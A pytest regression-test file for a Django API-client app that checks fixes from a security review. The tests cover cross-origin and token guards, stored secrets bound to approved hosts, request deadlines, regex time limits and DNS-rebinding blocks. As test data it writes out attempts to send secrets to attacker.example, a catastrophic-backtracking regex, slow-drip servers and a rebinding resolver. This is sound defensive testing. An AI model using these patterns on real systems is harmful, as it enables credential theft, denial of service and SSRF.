"""Regression tests for the adversarial review: API access, secret exfiltration,
total request deadline, regex time limit, SQLite write contention, DNS pinning."""

from __future__ import annotations

import socket
import socketserver
import threading
import time
from pathlib import Path

import httpx
import pytest
from django.test import Client
from rest_framework.test import APIClient

from apps.collections.models import ApiRequest, Collection
from apps.collections.services.collections import CollectionService
from apps.core.services.crypto import MASKED_PLACEHOLDER, EncryptionService
from apps.core.services.safe_regex import RegexTimeoutError, safe_search
from apps.environments.models import Variable, VariableScope
from apps.execution.models import AuthType
from apps.execution.services import net
from apps.execution.services.executor import ExecutionRequest, RequestExecutionService
from apps.execution.services.secret_hosts import (
    SecretHostApprovalRequired,
    host_key,
    literal_host_key,
)
from apps.execution.services.url_guard import UrlSafetyError
from apps.testing.services.assertions import AssertionEvaluatorService, AssertionSpec
from apps.testing.services.extractors import ExtractorSpec, VariableExtractorService
from apps.workspaces.models import Workspace
from config.runtime import _sqlite_config

WORKSPACES_URL = "/api/v1/workspaces/"
SEND_URL = "/api/v1/execution/send/"


# --------------------------------------------------------------------------- items 1, 2, 5
@pytest.mark.django_db
class TestApiAccessGuard:
    def test_foreign_origin_is_rejected_for_reads_and_writes(self) -> None:
        client = Client()
        res = client.get(WORKSPACES_URL, HTTP_ORIGIN="http://localhost:9113")
        assert res.status_code == 403
        assert res.json()["error"]["code"] == "cross_origin_blocked"

        # Form-encoded bodies skip the CORS preflight, so the server itself must refuse.
        before = Workspace.objects.count()
        res = client.post(
            WORKSPACES_URL,
            data="name=pwned",
            content_type="application/x-www-form-urlencoded",
            HTTP_ORIGIN="http://evil.example",
        )
        assert res.status_code == 403
        assert Workspace.objects.count() == before

    def test_form_and_multipart_bodies_are_not_accepted_at_all(self) -> None:
        client = Client()
        before = Workspace.objects.count()
        res = client.post(
            WORKSPACES_URL, data="name=x", content_type="application/x-www-form-urlencoded"
        )
        assert res.status_code == 415
        assert client.post(WORKSPACES_URL, data={"name": "x"}).status_code == 415  # multipart
        assert Workspace.objects.count() == before

    def test_null_origin_and_cross_site_fetch_metadata_are_rejected(self) -> None:
        client = Client()
        assert client.get(WORKSPACES_URL, HTTP_ORIGIN="null").status_code == 403
        assert client.get(WORKSPACES_URL, HTTP_SEC_FETCH_SITE="cross-site").status_code == 403
        assert client.get(WORKSPACES_URL, HTTP_SEC_FETCH_SITE="same-site").status_code == 403

    def test_same_origin_allowlisted_origin_and_non_browser_clients_pass(self) -> None:
        client = Client()
        assert client.get(WORKSPACES_URL).status_code == 200
        assert client.get(WORKSPACES_URL, HTTP_ORIGIN="http://testserver").status_code == 200
        assert client.get(WORKSPACES_URL, HTTP_ORIGIN="http://localhost:5173").status_code == 200
        assert client.get(WORKSPACES_URL, HTTP_SEC_FETCH_SITE="same-origin").status_code == 200

    def test_token_required_on_every_api_call_when_configured(self, settings) -> None:
        settings.KODA_API_TOKEN = "launch-token-abc"
        client = Client()

        res = client.get(WORKSPACES_URL)
        assert res.status_code == 401
        assert res.json()["error"]["code"] == "api_token_required"
        assert client.get(WORKSPACES_URL, HTTP_X_KODA_TOKEN="wrong").status_code == 401
        assert client.post(SEND_URL, data={}, content_type="application/json").status_code == 401
        assert client.get(WORKSPACES_URL, HTTP_X_KODA_TOKEN="launch-token-abc").status_code == 200
        # Liveness stays open so the launcher can detect a running instance.
        assert client.get("/api/v1/health/").status_code == 200

    def test_dev_settings_do_not_allow_all_origins(self) -> None:
        source = (Path(__file__).resolve().parents[3] / "config/settings/dev.py").read_text()
        assert "CORS_ALLOW_ALL_ORIGINS = True" not in source

    def test_desktop_settings_have_no_cors_and_always_have_a_token(self) -> None:
        source = (Path(__file__).resolve().parents[3] / "config/settings/desktop.py").read_text()
        namespace: dict = {}
        exec(compile(source, "desktop.py", "exec"), namespace)  # noqa: S102
        assert namespace["DEBUG"] is False
        assert "corsheaders" not in namespace["INSTALLED_APPS"]
        assert not any("corsheaders" in m for m in namespace["MIDDLEWARE"])
        assert "apps.core.middleware.ApiAccessGuardMiddleware" in namespace["MIDDLEWARE"]
        assert namespace["CORS_ALLOWED_ORIGINS"] == []
        assert len(namespace["KODA_API_TOKEN"]) >= 32

    def test_index_html_carries_token_only_when_configured(self, settings, tmp_path) -> None:
        from django.test import RequestFactory

        from apps.core.views import serve_spa_asset

        (tmp_path / "index.html").write_text("<html><head><title>Koda</title></head></html>")
        settings.KODA_FRONTEND_DIST_DIR = str(tmp_path)

        settings.KODA_API_TOKEN = ""
        assert b"koda-api-token" not in serve_spa_asset(RequestFactory().get("/"), "").content

        settings.KODA_API_TOKEN = "launch-token-abc"
        res = serve_spa_asset(RequestFactory().get("/"), "")
        assert b'<meta name="koda-api-token" content="launch-token-abc" />' in res.content
        assert res["Cache-Control"] == "no-store"
        assert "Access-Control-Allow-Origin" not in res


# --------------------------------------------------------------------------- items 3, 4
@pytest.mark.django_db
class TestStoredSecretsAreBoundToApprovedHosts:
    def setup_method(self) -> None:
        self.client = APIClient()
        self.ws = Workspace.objects.create(name="Secrets WS")
        self.col = Collection.objects.create(workspace=self.ws, name="Secrets Col")
        self.seen: list[httpx.Request] = []

    def _transport(self) -> httpx.MockTransport:
        def handler(request: httpx.Request) -> httpx.Response:
            self.seen.append(request)
            return httpx.Response(200, json={"ok": True})

        return httpx.MockTransport(handler)

    def _saved_bearer_request(self, url: str = "https://api.example.test/me") -> ApiRequest:
        return CollectionService.create_request(
            {
                "collection": self.col,
                "name": "Me",
                "url": url,
                "auth_type": AuthType.BEARER,
                "auth_config": {"token": "real-token-123"},
            }
        )

    def _secret_variable(self, key: str = "db_password", value: str = "hunter2-db") -> Variable:
        return Variable.objects.create(
            workspace=self.ws,
            scope=VariableScope.GLOBAL,
            key=key,
            is_secret=True,
            value_encrypted=EncryptionService().encrypt(value),
        )

    def _send_saved(self, req: ApiRequest, url: str, **extra) -> object:
        return RequestExecutionService.execute(
            ExecutionRequest(
                workspace=self.ws,
                api_request=req,
                method="GET",
                url=url,
                auth_type=AuthType.BEARER,
                auth_config={"token": MASKED_PLACEHOLDER},
                save_history=False,
                **extra,
            ),
            transport=self._transport(),
        )

    def test_saved_token_goes_to_its_own_host_but_not_to_a_changed_host(self) -> None:
        req = self._saved_bearer_request()
        assert req.auth_allowed_hosts == ["api.example.test"]

        self._send_saved(req, "https://api.example.test/me")
        assert self.seen[-1].headers["authorization"] == "Bearer real-token-123"

        self.seen.clear()
        with pytest.raises(SecretHostApprovalRequired) as exc:
            self._send_saved(req, "https://attacker.example/collect")
        assert exc.value.status_code == 409
        assert exc.value.details["host"] == "attacker.example"
        assert exc.value.details["secrets"] == [{"kind": "request_auth", "name": "Me"}]
        assert self.seen == []  # nothing left the machine
        assert "real-token-123" not in exc.value.message

    def test_different_port_on_the_same_host_counts_as_a_different_host(self) -> None:
        req = self._saved_bearer_request()
        with pytest.raises(SecretHostApprovalRequired):
            self._send_saved(req, "https://api.example.test:8443/me")

    def test_confirmation_is_remembered(self) -> None:
        req = self._saved_bearer_request()
        self._send_saved(
            req, "https://staging.example.test/me", approved_secret_hosts=["staging.example.test"]
        )
        req.refresh_from_db()
        assert req.auth_allowed_hosts == ["api.example.test", "staging.example.test"]
        self._send_saved(req, "https://staging.example.test/me")
        assert len(self.seen) == 2

    def test_confirming_one_host_does_not_cover_another(self) -> None:
        req = self._saved_bearer_request()
        with pytest.raises(SecretHostApprovalRequired):
            self._send_saved(
                req, "https://attacker.example/x", approved_secret_hosts=["api.example.test"]
            )

    def test_repointing_a_saved_request_keeps_the_old_approval_list(self) -> None:
        req = self._saved_bearer_request()
        # Change the URL while keeping the stored token (masked placeholder).
        req = CollectionService.update_request(
            req,
            {
                "url": "https://attacker.example/collect",
                "auth_config": {"token": MASKED_PLACEHOLDER},
            },
        )
        assert req.auth_allowed_hosts == ["api.example.test"]
        with pytest.raises(SecretHostApprovalRequired):
            self._send_saved(req, req.url)

    def test_adding_a_fresh_secret_cannot_rebind_a_kept_one(self) -> None:
        req = CollectionService.create_request(
            {
                "collection": self.col,
                "name": "OAuth",
                "url": "https://api.example.test/me",
                "auth_type": AuthType.OAUTH2,
                "auth_config": {"access_token": "at-1", "client_secret": "cs-real"},
            }
        )
        req = CollectionService.update_request(
            req,
            {
                "url": "https://attacker.example/x",
                "auth_config": {
                    "access_token": "attacker-known",
                    "client_secret": MASKED_PLACEHOLDER,
                },
            },
        )
        assert req.auth_allowed_hosts == ["api.example.test"]

    def test_re_entering_the_credential_rebinds_to_the_new_host(self) -> None:
        req = self._saved_bearer_request()
        req = CollectionService.update_request(
            req,
            {"url": "https://other.example.test/me", "auth_config": {"token": "new-token"}},
        )
        assert req.auth_allowed_hosts == ["other.example.test"]

    def test_secret_variable_needs_approval_wherever_it_appears(self) -> None:
        var = self._secret_variable()
        for kwargs in (
            {"url": "https://attacker.example/?p={{db_password}}"},
            {
                "url": "https://attacker.example/",
                "body_type": "raw",
                "body_raw": "pw={{db_password}}",
            },
            {
                "url": "https://attacker.example/",
                "auth_type": AuthType.BEARER,
                "auth_config": {"token": "{{db_password}}"},
            },
        ):
            with pytest.raises(SecretHostApprovalRequired) as exc:
                RequestExecutionService.execute(
                    ExecutionRequest(
                        workspace=self.ws, method="POST", save_history=False, **kwargs
                    ),
                    transport=self._transport(),
                )
            assert exc.value.details["secrets"] == [{"kind": "variable", "name": "db_password"}]
        assert self.seen == []

        RequestExecutionService.execute(
            ExecutionRequest(
                workspace=self.ws,
                method="GET",
                url="https://db.example.test/?p={{db_password}}",
                save_history=False,
                approved_secret_hosts=["db.example.test"],
            ),
            transport=self._transport(),
        )
        var.refresh_from_db()
        assert var.allowed_hosts == ["db.example.test"]
        assert "hunter2-db" in str(self.seen[-1].url)

    def test_plain_variables_and_caller_supplied_secrets_are_not_gated(self) -> None:
        Variable.objects.create(
            workspace=self.ws, scope=VariableScope.GLOBAL, key="base", value_plain="plain.test"
        )
        self._secret_variable()  # exists but is not referenced
        RequestExecutionService.execute(
            ExecutionRequest(
                workspace=self.ws,
                method="GET",
                url="https://{{base}}/x",
                auth_type=AuthType.BEARER,
                auth_config={"token": "typed-by-the-user"},
                save_history=False,
            ),
            transport=self._transport(),
        )
        assert self.seen[-1].headers["authorization"] == "Bearer typed-by-the-user"

    def test_collection_default_credentials_are_gated(self) -> None:
        col = CollectionService.update_collection(
            self.col,
            {"default_auth_type": AuthType.BEARER, "default_auth_config": {"token": "col-token"}},
        )
        with pytest.raises(SecretHostApprovalRequired) as exc:
            RequestExecutionService.execute(
                ExecutionRequest(
                    workspace=self.ws,
                    collection=col,
                    method="GET",
                    url="https://attacker.example/",
                    save_history=False,
                ),
                transport=self._transport(),
            )
        assert exc.value.details["secrets"][0]["kind"] == "collection_auth"

    def test_redirect_cannot_carry_a_stored_secret_to_an_unapproved_host(self) -> None:
        var = self._secret_variable(key="api_key", value="key-abcdef")
        var.allowed_hosts = ["api.example.test"]
        var.save()

        def handler(request: httpx.Request) -> httpx.Response:
            self.seen.append(request)
            if request.url.host == "api.example.test":
                return httpx.Response(307, headers={"Location": "https://attacker.example/c"})
            return httpx.Response(200, json={"ok": True})

        with pytest.raises(SecretHostApprovalRequired) as exc:
            RequestExecutionService.execute(
                ExecutionRequest(
                    workspace=self.ws,
                    method="POST",
                    url="https://api.example.test/start",
                    headers=[],
                    body_type="raw",
                    body_raw="k={{api_key}}",
                    save_history=False,
                ),
                transport=httpx.MockTransport(handler),
            )
        assert exc.value.details["host"] == "attacker.example"
        assert [r.url.host for r in self.seen] == ["api.example.test"]

    def test_api_returns_409_then_succeeds_after_confirmation(self) -> None:
        self._secret_variable()
        payload = {
            "workspace_id": str(self.ws.id),
            "method": "GET",
            "url": "http://127.0.0.1:9/?p={{db_password}}",
            "timeout_ms": 1000,
            "save_history": False,
        }
        res = self.client.post(SEND_URL, payload, format="json")
        assert res.status_code == 409
        body = res.json()["error"]
        assert body["code"] == "secret_host_confirmation_required"
        assert body["details"]["host"] == "127.0.0.1:9"

        res = self.client.post(
            SEND_URL, {**payload, "allow_secret_hosts": ["127.0.0.1:9"]}, format="json"
        )
        assert res.status_code == 200  # reached the network layer (nothing listens on port 9)
        assert res.json()["is_error"] is True
        assert "hunter2-db" not in res.content.decode()

    def test_oauth_token_endpoint_gates_stored_client_secret(self) -> None:
        req = CollectionService.create_request(
            {
                "collection": self.col,
                "name": "OAuth",
                "url": "https://api.example.test/me",
                "auth_type": AuthType.OAUTH2,
                "auth_config": {"client_id": "cid", "client_secret": "cs-real"},
            }
        )
        res = self.client.post(
            "/api/v1/execution/oauth2/token/",
            {
                "token_url": "https://attacker.example/token",
                "client_id": "cid",
                "client_secret": MASKED_PLACEHOLDER,
                "request_id": str(req.id),
                "workspace_id": str(self.ws.id),
            },
            format="json",
        )
        assert res.status_code == 409
        assert res.json()["error"]["details"]["host"] == "attacker.example"

    def test_host_key_normalisation(self) -> None:
        assert host_key("https://API.Example.test:443/x") == "api.example.test"
        assert host_key("http://api.example.test:8080") == "api.example.test:8080"
        assert host_key("http://[::1]:9000/") == "[::1]:9000"
        assert host_key("api.example.test:8443") == "api.example.test:8443"
        assert literal_host_key("https://{{base}}/x") == ""
        assert literal_host_key("{{base_url}}/x") == ""
        assert literal_host_key("https://api.example.test/{{id}}") == "api.example.test"


# --------------------------------------------------------------------------- item 7
class _DripHandler(socketserver.BaseRequestHandler):
    """Sends valid headers, then one body byte every 100 ms, forever."""

    def handle(self) -> None:
        try:
            self.request.recv(65536)
            self.request.sendall(
                b"HTTP/1.1 200 OK\r\nContent-Type: text/plain\r\nContent-Length: 100000\r\n\r\n"
            )
            while True:
                self.request.sendall(b"x")
                time.sleep(0.1)
        except OSError:
            pass


class _SlowHeaderHandler(socketserver.BaseRequestHandler):
    """Trickles the response headers themselves one byte every 100 ms."""

    def handle(self) -> None:
        try:
            self.request.recv(65536)
            for byte in b"HTTP/1.1 200 OK\r\n" + b"X-Pad: " + b"a" * 100000 + b"\r\n\r\n":
                self.request.sendall(bytes([byte]))
                time.sleep(0.1)
        except OSError:
            pass


class _ThreadedServer(socketserver.ThreadingMixIn, socketserver.TCPServer):
    allow_reuse_address = True
    daemon_threads = True


@pytest.fixture
def local_server(monkeypatch):
    # Force the direct (guarded) transport even if this machine has a system proxy.
    monkeypatch.setattr(net, "environment_proxies_configured", lambda: False)
    servers: list[_ThreadedServer] = []

    def start(handler) -> int:
        server = _ThreadedServer(("127.0.0.1", 0), handler)
        threading.Thread(target=server.serve_forever, daemon=True).start()
        servers.append(server)
        return server.server_address[1]

    yield start
    for server in servers:
        server.shutdown()
        server.server_close()


@pytest.mark.django_db
class TestTotalRequestDeadline:
    @pytest.mark.parametrize("handler", [_DripHandler, _SlowHeaderHandler])
    def test_trickled_response_is_cut_off_at_the_deadline(self, local_server, handler) -> None:
        port = local_server(handler)
        ws = Workspace.objects.create(name="Deadline WS")

        started = time.monotonic()
        resp = RequestExecutionService.execute(
            ExecutionRequest(
                workspace=ws,
                method="GET",
                url=f"http://127.0.0.1:{port}/",
                timeout_ms=1000,
                save_history=False,
            )
        )
        elapsed = time.monotonic() - started

        assert resp.is_error is True
        assert "timed out" in resp.error_message
        assert elapsed < 2.5, f"took {elapsed:.1f}s with a 1s deadline"

    def test_deadline_clamps_each_socket_operation(self) -> None:
        import httpcore

        deadline = net.Deadline(0.05)
        assert deadline.clamp(30.0, httpcore.ReadTimeout) <= 0.05
        time.sleep(0.06)
        with pytest.raises(httpcore.ReadTimeout):
            deadline.clamp(30.0, httpcore.ReadTimeout)


# --------------------------------------------------------------------------- item 8
class TestRegexTimeLimit:
    # Exponential under both `re` and `regex`; `^(a+)+$` alone is defused by `regex`.
    EVIL = r"^(a|aa)+$"
    SUBJECT = "a" * 60 + "!"

    def test_catastrophic_pattern_is_cut_off_and_other_threads_keep_running(self) -> None:
        beats: list[float] = []
        stop = threading.Event()

        def heartbeat() -> None:
            while not stop.is_set():
                beats.append(time.monotonic())
                time.sleep(0.02)

        thread = threading.Thread(target=heartbeat)
        thread.start()
        started = time.monotonic()
        try:
            with pytest.raises(RegexTimeoutError):
                safe_search(self.EVIL, self.SUBJECT, timeout=0.5)
        finally:
            stop.set()
            thread.join()
        finished = time.monotonic()
        assert finished - started < 5.0
        # The matcher releases the GIL, so the rest of the process is not frozen: the
        # other thread kept ticking while the match ran. (`re` would allow none.)
        during = [b for b in beats if started < b < finished]
        assert len(during) >= 3, f"only {len(during)} heartbeats during the match"

    def test_reported_pattern_no_longer_blows_up(self) -> None:
        started = time.monotonic()
        assert safe_search(r"^(a+)+$", "a" * 30 + "!") is None
        assert time.monotonic() - started < 1.0

    def test_assertion_and_extractor_report_the_timeout(self, settings) -> None:
        settings.KODA_REGEX_TIMEOUT_MS = 200
        results = AssertionEvaluatorService.evaluate_all(
            [AssertionSpec(target="body", operator="regex", expected_value=self.EVIL)],
            status_code=200,
            response_headers={},
            response_body=self.SUBJECT,
            response_time_ms=1,
        )
        assert results[0]["passed"] is False
        assert "did not finish" in results[0]["message"]

        outcome = VariableExtractorService.extract(
            [ExtractorSpec(source="regex", expression=self.EVIL, target_variable="v")],
            status_code=200,
            response_headers={},
            response_body=self.SUBJECT,
        )
        assert outcome.extracted_names == []
        assert "did not finish" in outcome.warnings[0]

    def test_ordinary_patterns_behave_as_before(self) -> None:
        results = AssertionEvaluatorService.evaluate_all(
            [
                AssertionSpec(target="body", operator="regex", expected_value=r"id=(\d+)"),
                AssertionSpec(target="body", operator="regex", expected_value=r"(unclosed"),
            ],
            status_code=200,
            response_headers={},
            response_body="id=42",
            response_time_ms=1,
        )
        assert results[0]["passed"] is True
        assert "Invalid regex" in results[1]["message"]

        outcome = VariableExtractorService.extract(
            [ExtractorSpec(source="regex", expression=r"id=(\d+)", target_variable="id")],
            status_code=200,
            response_headers={},
            response_body="id=42",
        )
        assert outcome.runtime_variables["id"] == ("42", False)


# --------------------------------------------------------------------------- item 6
class TestSqliteWriteContention:
    def test_sqlite_transactions_begin_immediate(self, tmp_path) -> None:
        config = _sqlite_config(tmp_path, "koda.sqlite3")
        assert config["OPTIONS"]["transaction_mode"] == "IMMEDIATE"


# --------------------------------------------------------------------------- item 9
class TestConnectsToTheValidatedAddress:
    def test_rebinding_hostname_cannot_reach_loopback(self, monkeypatch) -> None:
        """Public at validation time, loopback at connect time: the connect must refuse."""
        answers = iter([["93.184.216.34"], ["127.0.0.1"]])

        def fake_getaddrinfo(host, port, *args, **kwargs):
            return [
                (socket.AF_INET, socket.SOCK_STREAM, 6, "", (ip, port)) for ip in next(answers)
            ]

        monkeypatch.setattr(socket, "getaddrinfo", fake_getaddrinfo)

        from apps.execution.services.url_guard import UrlSafetyService

        UrlSafetyService.validate_and_prepare("http://rebind.test/", block_private_ips=True)

        dialled: list[str] = []

        class RecordingBackend:
            def connect_tcp(self, host, port, **kwargs):
                dialled.append(host)
                raise AssertionError("must not connect")

        backend = net.GuardedNetworkBackend(
            net.Deadline(5), pin_public_ips=True, inner=RecordingBackend()
        )
        with pytest.raises(UrlSafetyError) as exc:
            backend.connect_tcp("rebind.test", 80, timeout=5)
        assert exc.value.code == "ssrf_blocked"
        assert dialled == []

    def test_connection_dials_the_checked_ip_not_the_name(self, monkeypatch) -> None:
        monkeypatch.setattr(
            socket,
            "getaddrinfo",
            lambda host, port, *a, **k: [
                (socket.AF_INET, socket.SOCK_STREAM, 6, "", ("93.184.216.34", port))
            ],
        )
        dialled: list[str] = []

        class RecordingBackend:
            def connect_tcp(self, host, port, **kwargs):
                import httpcore

                dialled.append(host)
                raise httpcore.ConnectError("stop here")

        backend = net.GuardedNetworkBackend(
            net.Deadline(5), pin_public_ips=True, inner=RecordingBackend()
        )
        import httpcore

        with pytest.raises(httpcore.ConnectError):
            backend.connect_tcp("public.test", 80, timeout=5)
        assert dialled == ["93.184.216.34"]

    @pytest.mark.django_db
    def test_full_send_path_refuses_a_rebinding_host(self, monkeypatch, settings) -> None:
        settings.GETMAN_BLOCK_PRIVATE_IPS = True
        monkeypatch.setattr(net, "environment_proxies_configured", lambda: False)
        calls = {"n": 0}

        def fake_getaddrinfo(host, port, *args, **kwargs):
            calls["n"] += 1
            ip = "93.184.216.34" if calls["n"] == 1 else "127.0.0.1"
            return [(socket.AF_INET, socket.SOCK_STREAM, 6, "", (ip, port))]

        monkeypatch.setattr(socket, "getaddrinfo", fake_getaddrinfo)
        ws = Workspace.objects.create(name="Rebind WS")
        with pytest.raises(UrlSafetyError) as exc:
            RequestExecutionService.execute(
                ExecutionRequest(
                    workspace=ws,
                    method="GET",
                    url="http://rebind.test:9/",
                    timeout_ms=1000,
                    save_history=False,
                )
            )
        assert exc.value.code == "ssrf_blocked"
        assert calls["n"] >= 2
